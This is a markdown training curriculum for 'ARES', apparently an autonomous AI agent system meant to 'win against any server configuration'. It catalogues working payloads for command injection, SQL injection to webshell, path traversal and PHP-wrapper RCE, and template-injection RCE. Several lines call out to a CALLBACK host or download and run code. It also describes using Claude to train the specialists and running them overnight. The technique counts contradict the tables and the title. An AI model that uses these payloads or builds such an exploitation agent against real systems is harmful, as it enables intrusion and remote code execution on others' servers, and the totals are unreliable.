# ARES Training Curriculum — Top 1000 Server Exploits

## Overview
This curriculum trains each specialist agent on every known technique for exploiting servers.
Organized by specialist domain, difficulty level, and CVE reference.
Progress is tracked in the dashboard and metrics database.

**Goal**: Train ARES to win against any server configuration, every time.

---

## Curriculum Structure

Each exploit has:
- **ID**: Unique identifier (e.g., `CMDI-001`)
- **Technique**: What the exploit does
- **Payloads**: Actual strings/code the specialist sends
- **Difficulty**: 1-5 (1=trivial, 5=requires chaining)
- **CVEs**: Real-world examples
- **Status**: NOT_STARTED / TRAINING / PASSED / MASTERED

A specialist **PASSES** a technique when it achieves RCE on 3 consecutive runs.
A specialist **MASTERS** a technique when it achieves RCE in under 5 seconds.

---

## 1. COMMAND INJECTION SPECIALIST (CMDi)

### 1.1 Separators (Difficulty 1-2)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| CMDI-001 | Semicolon separator | `; id` | - | NOT_STARTED |
| CMDI-002 | Pipe separator | `\| id` | - | NOT_STARTED |
| CMDI-003 | Double pipe (OR) | `\|\| id` | - | NOT_STARTED |
| CMDI-004 | Ampersand background | `& id` | - | NOT_STARTED |
| CMDI-005 | Double ampersand (AND) | `&& id` | - | NOT_STARTED |
| CMDI-006 | Newline injection | `%0aid` | - | NOT_STARTED |
| CMDI-007 | CRLF injection | `%0d%0aid` | - | NOT_STARTED |

### 1.2 Substitution (Difficulty 1-2)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| CMDI-010 | Backtick substitution | `` `id` `` | - | NOT_STARTED |
| CMDI-011 | Dollar-paren substitution | `$(id)` | - | NOT_STARTED |
| CMDI-012 | Dollar-brace expansion | `${IFS}id` | - | NOT_STARTED |

### 1.3 Encoding Bypasses (Difficulty 2-3)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| CMDI-020 | URL encoding | `%69%64` | - | NOT_STARTED |
| CMDI-021 | Double URL encoding | `%2569%2564` | - | NOT_STARTED |
| CMDI-022 | Hex encoding (bash) | `$'\x69\x64'` | - | NOT_STARTED |
| CMDI-023 | Octal encoding | `$(printf '\151\144')` | - | NOT_STARTED |
| CMDI-024 | Base64 wrapping | `echo aWQ=\|base64 -d\|sh` | - | NOT_STARTED |
| CMDI-025 | Unicode encoding | `\uff1b id` | - | NOT_STARTED |

### 1.4 Globbing & Wildcards (Difficulty 3)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| CMDI-030 | Wildcard command | `/bin/i?` | - | NOT_STARTED |
| CMDI-031 | Brace expansion | `{id,}` | - | NOT_STARTED |
| CMDI-032 | Character class | `/bin/[i]d` | - | NOT_STARTED |

### 1.5 IFS Manipulation (Difficulty 3)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| CMDI-040 | IFS space bypass | `cat${IFS}/etc/passwd` | - | NOT_STARTED |
| CMDI-041 | Tab bypass | `cat%09/etc/passwd` | - | NOT_STARTED |
| CMDI-042 | Input redirection | `cat</etc/passwd` | - | NOT_STARTED |

### 1.6 Concatenation (Difficulty 2-3)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| CMDI-050 | Quote concatenation | `i''d` | - | NOT_STARTED |
| CMDI-051 | Backslash break | `i\d` | - | NOT_STARTED |
| CMDI-052 | Variable concat | `a=i;b=d;$a$b` | - | NOT_STARTED |

### 1.7 Wrapper Execution (Difficulty 3-4)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| CMDI-060 | Python wrapper | `python3 -c "__import__('os').system('id')"` | - | NOT_STARTED |
| CMDI-061 | Perl wrapper | `perl -e 'system("id")'` | - | NOT_STARTED |
| CMDI-062 | Ruby wrapper | `ruby -e 'system("id")'` | - | NOT_STARTED |
| CMDI-063 | PHP wrapper | `php -r 'system("id");'` | - | NOT_STARTED |
| CMDI-064 | AWK wrapper | `awk 'BEGIN{system("id")}'` | - | NOT_STARTED |
| CMDI-065 | Find -exec | `find / -name passwd -exec cat {} \;` | - | NOT_STARTED |
| CMDI-066 | Xargs wrapper | `echo id \| xargs sh -c` | - | NOT_STARTED |

### 1.8 Blind Detection (Difficulty 2-3)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| CMDI-070 | Sleep-based | `; sleep 5` | - | NOT_STARTED |
| CMDI-071 | DNS callback | `; nslookup CALLBACK` | - | NOT_STARTED |
| CMDI-072 | HTTP callback | `; curl CALLBACK` | - | NOT_STARTED |
| CMDI-073 | File write check | `; echo ARES > /tmp/ares_check` | - | NOT_STARTED |

### 1.9 Famous CMDi CVEs (Difficulty 2-5)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| CMDI-100 | Shellshock | `() { :; }; echo; /bin/id` | CVE-2014-6271 | NOT_STARTED |
| CMDI-101 | Log4Shell | `${jndi:ldap://CALLBACK/a}` | CVE-2021-44228 | NOT_STARTED |
| CMDI-102 | Spring4Shell | (class loader manipulation) | CVE-2022-22965 | NOT_STARTED |
| CMDI-103 | PHP-CGI argument injection | `?-s` | CVE-2012-1823 | NOT_STARTED |
| CMDI-104 | PHP-CGI (2024) | `?-d+allow_url_include=1` | CVE-2024-4577 | NOT_STARTED |
| CMDI-105 | Apache Struts OGNL | `%{(#cmd='id').(@java...)}` | CVE-2017-5638 | NOT_STARTED |
| CMDI-106 | Dirty Pipe privesc | (kernel pipe exploit) | CVE-2022-0847 | NOT_STARTED |
| CMDI-107 | Sudo Baron Samedit | (heap overflow) | CVE-2021-3156 | NOT_STARTED |
| CMDI-108 | Polkit pkexec | (memory corruption) | CVE-2021-4034 | NOT_STARTED |
| CMDI-109 | GitLab ExifTool RCE | (image metadata injection) | CVE-2021-22205 | NOT_STARTED |
| CMDI-110 | Confluence OGNL | (template injection) | CVE-2022-26134 | NOT_STARTED |
| CMDI-111 | Jenkins Script Console | (Groovy code execution) | CVE-2024-23897 | NOT_STARTED |
| CMDI-112 | Citrix ADC RCE | (path traversal to RCE) | CVE-2019-19781 | NOT_STARTED |
| CMDI-113 | F5 BIG-IP iControl | (REST API auth bypass + RCE) | CVE-2022-1388 | NOT_STARTED |
| CMDI-114 | VMware vCenter | (file upload to RCE) | CVE-2021-21985 | NOT_STARTED |
| CMDI-115 | MOVEit Transfer SQLi+RCE | (SQL injection to RCE) | CVE-2023-34362 | NOT_STARTED |

### 1.10 Windows Command Injection (Difficulty 2-4)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| CMDI-150 | CMD whoami | `& whoami` | - | NOT_STARTED |
| CMDI-151 | PowerShell exec | `; powershell -c "whoami"` | - | NOT_STARTED |
| CMDI-152 | PowerShell encoded | `powershell -enc BASE64` | - | NOT_STARTED |
| CMDI-153 | CMD /c chaining | `\| cmd /c whoami` | - | NOT_STARTED |
| CMDI-154 | Certutil download | `certutil -urlcache -f URL` | - | NOT_STARTED |

**CMDi Total: 65 techniques**

---

## 2. SQL INJECTION SPECIALIST (SQLi)

### 2.1 Error-Based (Difficulty 2-3)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| SQLI-001 | UNION SELECT | `' UNION SELECT NULL--` | - | NOT_STARTED |
| SQLI-002 | UNION data extract | `' UNION SELECT username,password FROM users--` | - | NOT_STARTED |
| SQLI-003 | MySQL extractvalue | `' AND extractvalue(1,concat(0x7e,version()))--` | - | NOT_STARTED |
| SQLI-004 | MySQL updatexml | `' AND updatexml(1,concat(0x7e,version()),1)--` | - | NOT_STARTED |
| SQLI-005 | MSSQL convert | `' AND 1=convert(int,@@version)--` | - | NOT_STARTED |
| SQLI-006 | Oracle UTL_INADDR | `' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT user FROM dual))--` | - | NOT_STARTED |
| SQLI-007 | PostgreSQL cast error | `' AND 1=CAST(version() AS int)--` | - | NOT_STARTED |

### 2.2 Blind Boolean (Difficulty 3)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| SQLI-010 | AND 1=1 / 1=2 | `' AND 1=1--` vs `' AND 1=2--` | - | NOT_STARTED |
| SQLI-011 | SUBSTRING extract | `' AND SUBSTRING(username,1,1)='a'--` | - | NOT_STARTED |
| SQLI-012 | ASCII binary search | `' AND ASCII(SUBSTRING((SELECT database()),1,1))>64--` | - | NOT_STARTED |

### 2.3 Blind Time-Based (Difficulty 3)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| SQLI-020 | MySQL SLEEP | `' AND SLEEP(5)--` | - | NOT_STARTED |
| SQLI-021 | MySQL BENCHMARK | `' AND BENCHMARK(5000000,SHA1('test'))--` | - | NOT_STARTED |
| SQLI-022 | PostgreSQL pg_sleep | `'; SELECT pg_sleep(5)--` | - | NOT_STARTED |
| SQLI-023 | MSSQL WAITFOR | `'; WAITFOR DELAY '0:0:5'--` | - | NOT_STARTED |
| SQLI-024 | Oracle DBMS_PIPE | `' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--` | - | NOT_STARTED |
| SQLI-025 | SQLite randomblob | `' AND 1=randomblob(500000000)--` | - | NOT_STARTED |

### 2.4 Stacked Queries (Difficulty 3)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| SQLI-030 | Basic stacked | `'; SELECT 1--` | - | NOT_STARTED |
| SQLI-031 | Create table | `'; CREATE TABLE ares(data TEXT)--` | - | NOT_STARTED |
| SQLI-032 | Insert data | `'; INSERT INTO users VALUES('admin','hacked')--` | - | NOT_STARTED |

### 2.5 WAF Bypass Techniques (Difficulty 3-4)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| SQLI-040 | MySQL comment bypass | `' /*!50000UNION*/ SELECT NULL--` | - | NOT_STARTED |
| SQLI-041 | Case randomization | `' uNiOn SeLeCt NULL--` | - | NOT_STARTED |
| SQLI-042 | Space-to-comment | `'/**/UNION/**/SELECT/**/NULL--` | - | NOT_STARTED |
| SQLI-043 | Hex encoding | `' UNION SELECT 0x61646d696e--` | - | NOT_STARTED |
| SQLI-044 | Double URL encode | `%2527%2520UNION%2520SELECT` | - | NOT_STARTED |
| SQLI-045 | Null byte | `'%00 UNION SELECT NULL--` | - | NOT_STARTED |
| SQLI-046 | HPP (param pollution) | `id=1&id=' UNION SELECT NULL--` | - | NOT_STARTED |

### 2.6 SQLi to RCE Escalation (Difficulty 4-5)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| SQLI-050 | MySQL INTO OUTFILE | `' UNION SELECT '<?php system(...)' INTO OUTFILE '/var/www/html/shell.php'--` | - | NOT_STARTED |
| SQLI-051 | MySQL LOAD_FILE | `' UNION SELECT LOAD_FILE('/etc/passwd')--` | - | NOT_STARTED |
| SQLI-052 | MSSQL xp_cmdshell | `'; EXEC xp_cmdshell 'whoami'--` | - | NOT_STARTED |
| SQLI-053 | PostgreSQL COPY PROGRAM | `'; COPY ares FROM PROGRAM 'id'--` | CVE-2019-9193 | NOT_STARTED |
| SQLI-054 | MySQL UDF | (load malicious .so) | - | NOT_STARTED |
| SQLI-055 | SQLite attach + PHP | `'; ATTACH DATABASE '/var/www/html/s.php' AS s; CREATE TABLE s.t(d TEXT); INSERT INTO s.t VALUES('<?php system($_GET[c]);?>');--` | - | NOT_STARTED |

### 2.7 NoSQL Injection (Difficulty 3)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| SQLI-060 | MongoDB operator | `{"$gt": ""}` | - | NOT_STARTED |
| SQLI-061 | MongoDB $ne bypass | `{"username":{"$ne":null},"password":{"$ne":null}}` | - | NOT_STARTED |
| SQLI-062 | MongoDB $regex | `{"username":"admin","password":{"$regex":"^a"}}` | - | NOT_STARTED |
| SQLI-063 | MongoDB $where | `{"$where":"this.password=='admin'"}` | - | NOT_STARTED |

### 2.8 Famous SQLi CVEs (Difficulty 3-5)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| SQLI-100 | WordPress WP_Query | (parameter injection) | CVE-2022-21661 | NOT_STARTED |
| SQLI-101 | Drupal Drupalgeddon | (property injection) | CVE-2014-3704 | NOT_STARTED |
| SQLI-102 | MOVEit SQLi | (API injection) | CVE-2023-34362 | NOT_STARTED |
| SQLI-103 | Fortinet FortiOS | (auth bypass via SQLi) | CVE-2022-40684 | NOT_STARTED |
| SQLI-104 | Magento Shoplift | (SQL injection) | CVE-2015-1397 | NOT_STARTED |
| SQLI-105 | Joomla SQLi | (core SQL injection) | CVE-2015-7297 | NOT_STARTED |

**SQLi Total: 45 techniques**

---

## 3. PATH TRAVERSAL / LFI SPECIALIST (Path)

### 3.1 Basic Traversal (Difficulty 1-2)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| PATH-001 | Direct ../ traversal | `../../../etc/passwd` | - | NOT_STARTED |
| PATH-002 | Null byte truncation | `../../../etc/passwd%00` | - | NOT_STARTED |
| PATH-003 | Absolute path | `/etc/passwd` | - | NOT_STARTED |
| PATH-004 | Deep traversal | `../../../../../../../../../../etc/passwd` | - | NOT_STARTED |

### 3.2 Encoding Bypasses (Difficulty 2-3)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| PATH-010 | URL encode ../ | `..%2f..%2f..%2fetc/passwd` | - | NOT_STARTED |
| PATH-011 | Double URL encode | `%252e%252e%252fetc/passwd` | - | NOT_STARTED |
| PATH-012 | UTF-8 overlong | `..%c0%afetc/passwd` | - | NOT_STARTED |
| PATH-013 | Dotdot stripped bypass | `....//....//etc/passwd` | - | NOT_STARTED |
| PATH-014 | Backslash variant | `..\\..\\..\\etc\\passwd` | - | NOT_STARTED |

### 3.3 PHP Wrappers (Difficulty 2-4)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| PATH-020 | php://filter base64 | `php://filter/convert.base64-encode/resource=index` | - | NOT_STARTED |
| PATH-021 | php://filter rot13 | `php://filter/read=string.rot13/resource=index.php` | - | NOT_STARTED |
| PATH-022 | php://filter iconv | `php://filter/convert.iconv.UTF-8.UTF-16/resource=index.php` | - | NOT_STARTED |
| PATH-023 | php://input POST RCE | `php://input` (POST: `<?php system('id'); ?>`) | - | NOT_STARTED |
| PATH-024 | data:// wrapper RCE | `data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==` | - | NOT_STARTED |
| PATH-025 | expect:// wrapper | `expect://id` | - | NOT_STARTED |
| PATH-026 | phar:// deserialization | `phar://uploads/evil.phar/test` | - | NOT_STARTED |
| PATH-027 | zip:// wrapper | `zip://uploads/evil.zip#shell.php` | - | NOT_STARTED |

### 3.4 Log Poisoning (Difficulty 4)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| PATH-030 | Apache access log | Inject via User-Agent, include `/var/log/apache2/access.log` | - | NOT_STARTED |
| PATH-031 | Apache error log | Include `/var/log/apache2/error.log` | - | NOT_STARTED |
| PATH-032 | SSH auth log | Inject via username, include `/var/log/auth.log` | - | NOT_STARTED |
| PATH-033 | Mail log | Inject via SMTP, include `/var/log/mail.log` | - | NOT_STARTED |
| PATH-034 | FTP log | Include `/var/log/vsftpd.log` | - | NOT_STARTED |
| PATH-035 | PHP session file | Include `/tmp/sess_SESSIONID` | - | NOT_STARTED |

### 3.5 Proc Filesystem (Difficulty 3-4)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| PATH-040 | /proc/self/environ | Read environment variables | - | NOT_STARTED |
| PATH-041 | /proc/self/fd/ | Read open file descriptors | - | NOT_STARTED |
| PATH-042 | /proc/self/cmdline | Read process command line | - | NOT_STARTED |

### 3.6 Famous Path/LFI CVEs (Difficulty 2-4)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| PATH-100 | Apache 2.4.49 traversal | `/cgi-bin/.%2e/.%2e/etc/passwd` | CVE-2021-41773 | NOT_STARTED |
| PATH-101 | Apache 2.4.50 bypass | `/cgi-bin/.%2e/.%2e/bin/sh` | CVE-2021-42013 | NOT_STARTED |
| PATH-102 | Grafana path traversal | `/public/plugins/../../../etc/passwd` | CVE-2021-43798 | NOT_STARTED |
| PATH-103 | Citrix ADC traversal | `/vpn/../vpns/cfg/smb.conf` | CVE-2019-19781 | NOT_STARTED |
| PATH-104 | Nginx alias misconfiguration | `/static../etc/passwd` | - | NOT_STARTED |
| PATH-105 | Spring Cloud Function | (SpEL injection via path) | CVE-2022-22963 | NOT_STARTED |
| PATH-106 | Atlassian Confluence LFI | (path traversal) | CVE-2019-3396 | NOT_STARTED |

**Path Total: 35 techniques**

---

## 4. TEMPLATE INJECTION SPECIALIST (SSTI)

### 4.1 Detection Probes (Difficulty 1)
| ID | Technique | Payload | CVEs | Status |
|---|---|---|---|---|
| SSTI-001 | Jinja2/Twig math | `{{7*7}}` -> 49 | - | NOT_STARTED |
| SSTI-002 | Mako/EL math | `${7*7}` -> 49 | - | NOT_STARTED |
| SSTI-003 | Ruby ERB | `<%= 7*7 %>` -> 49 | - | NOT_STARTED |
| SSTI-004 | Freemarker | `${7*7}` -> 49 | - | NOT_STARTED |
| SSTI-005 | Pug/Jade | `#{7*7}` -> 49 | - | NOT_STARTED |
| SSTI-006 | Smarty | `{7*7}` -> 49 | - | NOT_STARTED |
| SSTI-007 | Jinja2 string multiply | `{{'7'*7}}` -> 7777777 | - | NOT_STARTED |

### 4.2 Jinja2 RCE (Difficulty 3-4)
| ID | Technique | Payload | Status |
|---|---|---|---|
| SSTI-010 | Class traversal | `{{''.__class__.__mro__[2].__subclasses__()}}` | NOT_STARTED |
| SSTI-011 | Cycler globals | `{{cycler.__init__.__globals__.os.popen('id').read()}}` | NOT_STARTED |
| SSTI-012 | Request application | `{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}` | NOT_STARTED |
| SSTI-013 | Config object | `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` | NOT_STARTED |
| SSTI-014 | Lipsum globals | `{{lipsum.__globals__.os.popen('id').read()}}` | NOT_STARTED |
| SSTI-015 | For loop + warning | `{%for x in ''.__class__.__mro__[2].__subclasses__()%}{%if 'warning'in x.__name__%}...` | NOT_STARTED |

### 4.3 Twig RCE (Difficulty 3)
| ID | Technique | Payload | Status |
|---|---|---|---|
| SSTI-020 | Filter callback | `{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}` | NOT_STARTED |
| SSTI-021 | Array filter | `{{['id']\|filter('system')}}` | NOT_STARTED |

### 4.4 Other Engines (Difficulty 3-5)
| ID | Technique | Engine | Status |
|---|---|---|---|
| SSTI-030 | Freemarker Execute | Freemarker | NOT_STARTED |
| SSTI-031 | Mako import | Mako | NOT_STARTED |
| SSTI-032 | Velocity Runtime | Velocity | NOT_STARTED |
| SSTI-033 | ERB system() | ERB | NOT_STARTED |
| SSTI-034 | Handlebars RCE | Handlebars | NOT_STARTED |
| SSTI-035 | Pug code injection | Pug/Jade | NOT_STARTED |
| SSTI-036 | Smarty {php} tag | Smarty | NOT_STARTED |
| SSTI-037 | Thymeleaf SpEL | Thymeleaf | NOT_STARTED |
| SSTI-038 | Razor @{} | ASP.NET Razor | NOT_STARTED |

### 4.5 Famous SSTI CVEs
| ID | Technique | CVEs | Status |
|---|---|---|---|
| SSTI-100 | Confluence OGNL injection | CVE-2022-26134 | NOT_STARTED |
| SSTI-101 | Apache Struts OGNL | CVE-2017-5638 | NOT_STARTED |
| SSTI-102 | Spring View Manipulation | CVE-2022-22963 | NOT_STARTED |
| SSTI-103 | Jinja2 sandbox escape | CVE-2019-8341 | NOT_STARTED |

**SSTI Total: 30 techniques**

---

## 5. DESERIALIZATION SPECIALIST (Deser)

### 5.1 PHP Deserialization (Difficulty 2-4)
| ID | Technique | Status |
|---|---|---|
| DESER-001 | PHP unserialize basic | NOT_STARTED |
| DESER-002 | PHP __destruct gadget | NOT_STARTED |
| DESER-003 | PHP __wakeup gadget | NOT_STARTED |
| DESER-004 | PHP __toString chain | NOT_STARTED |
| DESER-005 | Phar deserialization | NOT_STARTED |
| DESER-006 | Laravel POP chain | NOT_STARTED |
| DESER-007 | WordPress POP chain | NOT_STARTED |

### 5.2 Java Deserialization (Difficulty 4-5)
| ID | Technique | CVEs | Status |
|---|---|---|---|
| DESER-010 | Commons Collections 1-7 | CVE-2015-7501 | NOT_STARTED |
| DESER-011 | Commons Beanutils | CVE-2019-10086 | NOT_STARTED |
| DESER-012 | Spring Framework | CVE-2016-1000027 | NOT_STARTED |
| DESER-013 | JBoss/WildFly | CVE-2017-12149 | NOT_STARTED |
| DESER-014 | WebLogic T3 | CVE-2020-14882 | NOT_STARTED |
| DESER-015 | Jenkins CLI | CVE-2017-1000353 | NOT_STARTED |
| DESER-016 | Fastjson autoType | CVE-2022-25845 | NOT_STARTED |

### 5.3 Python Deserialization (Difficulty 3)
| ID | Technique | Status |
|---|---|---|
| DESER-020 | Pickle RCE | NOT_STARTED |
| DESER-021 | PyYAML unsafe_load | NOT_STARTED |
| DESER-022 | Shelve module | NOT_STARTED |
| DESER-023 | Dill module | NOT_STARTED |

### 5.4 .NET / Node.js / Ruby (Difficulty 3-5)
| ID | Technique | CVEs | Status |
|---|---|---|---|
| DESER-030 | .NET BinaryFormatter | CVE-2020-1147 | NOT_STARTED |
| DESER-031 | .NET ObjectStateFormatter | - | NOT_STARTED |
| DESER-032 | .NET ViewState | - | NOT_STARTED |
| DESER-033 | Node.js prototype pollution | CVE-2019-10744 | NOT_STARTED |
| DESER-034 | Node.js serialize-javascript | CVE-2019-16769 | NOT_STARTED |
| DESER-035 | Ruby Marshal | CVE-2013-0156 | NOT_STARTED |

**Deser Total: 25 techniques**

---

## 6. AUTHENTICATION BYPASS SPECIALIST (Auth)

### 6.1 Credential Attacks (Difficulty 1-2)
| ID | Technique | Status |
|---|---|---|
| AUTH-001 | Default credentials | NOT_STARTED |
| AUTH-002 | Common password spray | NOT_STARTED |
| AUTH-003 | Credential stuffing | NOT_STARTED |

### 6.2 JWT Attacks (Difficulty 2-4)
| ID | Technique | CVEs | Status |
|---|---|---|---|
| AUTH-010 | JWT alg=none | CVE-2018-0114 | NOT_STARTED |
| AUTH-011 | JWT RS256->HS256 confusion | - | NOT_STARTED |
| AUTH-012 | JWT KID path traversal | - | NOT_STARTED |
| AUTH-013 | JWT KID SQL injection | - | NOT_STARTED |
| AUTH-014 | JWT weak secret brute | - | NOT_STARTED |
| AUTH-015 | JWT JKU/X5U header injection | - | NOT_STARTED |

### 6.3 Session Attacks (Difficulty 2-4)
| ID | Technique | Status |
|---|---|---|
| AUTH-020 | Session fixation | NOT_STARTED |
| AUTH-021 | Session prediction | NOT_STARTED |
| AUTH-022 | Cookie manipulation | NOT_STARTED |
| AUTH-023 | CSRF to account takeover | NOT_STARTED |

### 6.4 Access Control (Difficulty 2-3)
| ID | Technique | Status |
|---|---|---|
| AUTH-030 | IDOR (direct object ref) | NOT_STARTED |
| AUTH-031 | Forced browsing to admin | NOT_STARTED |
| AUTH-032 | Parameter pollution | NOT_STARTED |
| AUTH-033 | Mass assignment | NOT_STARTED |
| AUTH-034 | HTTP verb tampering | NOT_STARTED |
| AUTH-035 | Path-based bypass (/admin;/) | NOT_STARTED |

### 6.5 Header-Based Bypass (Difficulty 3)
| ID | Technique | Status |
|---|---|---|
| AUTH-040 | X-Forwarded-For: 127.0.0.1 | NOT_STARTED |
| AUTH-041 | X-Original-URL bypass | NOT_STARTED |
| AUTH-042 | X-Rewrite-URL bypass | NOT_STARTED |
| AUTH-043 | Custom debug headers | NOT_STARTED |

### 6.6 OAuth/SSO Attacks (Difficulty 4-5)
| ID | Technique | Status |
|---|---|---|
| AUTH-050 | OAuth redirect_uri bypass | NOT_STARTED |
| AUTH-051 | OAuth state parameter CSRF | NOT_STARTED |
| AUTH-052 | SAML response manipulation | NOT_STARTED |
| AUTH-053 | Open redirect chain | NOT_STARTED |

### 6.7 Famous Auth CVEs
| ID | Technique | CVEs | Status |
|---|---|---|---|
| AUTH-100 | ProxyShell Exchange chain | CVE-2021-34473 | NOT_STARTED |
| AUTH-101 | Fortinet auth bypass | CVE-2022-40684 | NOT_STARTED |
| AUTH-102 | Zoho ManageEngine | CVE-2022-47966 | NOT_STARTED |
| AUTH-103 | Spring Security bypass | CVE-2023-20860 | NOT_STARTED |
| AUTH-104 | Ivanti Connect Secure | CVE-2024-21887 | NOT_STARTED |

**Auth Total: 35 techniques**

---

## 7. BRUTE FORCE & SERVICE EXPLOITS (Brute)

### 7.1 Network Service Brute Force (Difficulty 1-3)
| ID | Technique | Status |
|---|---|---|
| BRUTE-001 | SSH password brute | NOT_STARTED |
| BRUTE-002 | FTP password brute | NOT_STARTED |
| BRUTE-003 | FTP anonymous login | NOT_STARTED |
| BRUTE-004 | HTTP Basic auth brute | NOT_STARTED |
| BRUTE-005 | HTTP form brute | NOT_STARTED |
| BRUTE-006 | SMB brute force | NOT_STARTED |
| BRUTE-007 | RDP brute force | NOT_STARTED |
| BRUTE-008 | Password spray | NOT_STARTED |
| BRUTE-009 | SNMP community string | NOT_STARTED |
| BRUTE-010 | LDAP bind brute | NOT_STARTED |

### 7.2 Service Exploits — Redis (Difficulty 2-4)
| ID | Technique | CVEs | Status |
|---|---|---|---|
| BRUTE-020 | Redis unauth webshell | - | NOT_STARTED |
| BRUTE-021 | Redis crontab write | - | NOT_STARTED |
| BRUTE-022 | Redis SSH key write | - | NOT_STARTED |
| BRUTE-023 | Redis Lua sandbox escape | CVE-2022-0543 | NOT_STARTED |
| BRUTE-024 | Redis module load | - | NOT_STARTED |

### 7.3 Service Exploits — Databases (Difficulty 2-4)
| ID | Technique | CVEs | Status |
|---|---|---|---|
| BRUTE-030 | MySQL default root | CVE-2012-2122 | NOT_STARTED |
| BRUTE-031 | MySQL INTO OUTFILE | - | NOT_STARTED |
| BRUTE-032 | MySQL UDF plugin | - | NOT_STARTED |
| BRUTE-033 | PostgreSQL COPY RCE | CVE-2019-9193 | NOT_STARTED |
| BRUTE-034 | PostgreSQL lo_export | - | NOT_STARTED |
| BRUTE-035 | MongoDB no-auth | - | NOT_STARTED |
| BRUTE-036 | Elasticsearch RCE | CVE-2015-1427 | NOT_STARTED |
| BRUTE-037 | CouchDB RCE | CVE-2017-12635 | NOT_STARTED |

### 7.4 Service Exploits — Infrastructure (Difficulty 3-5)
| ID | Technique | CVEs | Status |
|---|---|---|---|
| BRUTE-040 | Docker unauth API | - | NOT_STARTED |
| BRUTE-041 | Docker container escape | CVE-2019-5736 | NOT_STARTED |
| BRUTE-042 | Kubernetes API unauth | - | NOT_STARTED |
| BRUTE-043 | etcd unauth read | - | NOT_STARTED |
| BRUTE-044 | Consul RCE | CVE-2018-19653 | NOT_STARTED |
| BRUTE-045 | Hadoop YARN RCE | - | NOT_STARTED |
| BRUTE-046 | Jenkins Script Console | CVE-2024-23897 | NOT_STARTED |

### 7.5 Service Exploits — Network (Difficulty 2-5)
| ID | Technique | CVEs | Status |
|---|---|---|---|
| BRUTE-050 | SMB EternalBlue | CVE-2017-0144 | NOT_STARTED |
| BRUTE-051 | SMBGhost | CVE-2020-0796 | NOT_STARTED |
| BRUTE-052 | OpenSSH regreSSHion | CVE-2024-6387 | NOT_STARTED |
| BRUTE-053 | Heartbleed | CVE-2014-0160 | NOT_STARTED |
| BRUTE-054 | SMTP open relay | - | NOT_STARTED |
| BRUTE-055 | SNMP write community | - | NOT_STARTED |

**Brute Total: 35 techniques**

---

## Summary

| Specialist | Techniques | CVEs Referenced | Status |
|---|---|---|---|
| CMDi | 65 | 16 | 0/65 passed |
| SQLi | 45 | 8 | 0/45 passed |
| Path | 35 | 7 | 0/35 passed |
| SSTI | 30 | 4 | 0/30 passed |
| Deser | 25 | 10 | 0/25 passed |
| Auth | 35 | 5 | 0/35 passed |
| Brute | 35 | 12 | 0/35 passed |
| **TOTAL** | **270** | **62** | **0/270** |

**Target: All 270 techniques PASSED. All 62 CVEs reproduced.**

---

## Training Pipeline

```
For each technique in curriculum:
  1. Deploy vulnerable Docker target
  2. Run specialist with Claude AI (learning)
  3. Record decision + outcome
  4. Distill into Q-table
  5. Run specialist WITHOUT Claude (validation)
  6. If 3/3 consecutive RCE: mark PASSED
  7. If RCE in <5s: mark MASTERED
  8. Record to metrics DB + dashboard
```

## Overnight Automation

```bash
# Run full curriculum overnight
python3 scripts/run_curriculum.py --all --overnight

# Run specific specialist
python3 scripts/run_curriculum.py --specialist cmdi --start CMDI-001

# Resume from last checkpoint
python3 scripts/run_curriculum.py --resume
```

---

*3 MILES UP — 3 MILES DOWN — CURRAHEE*
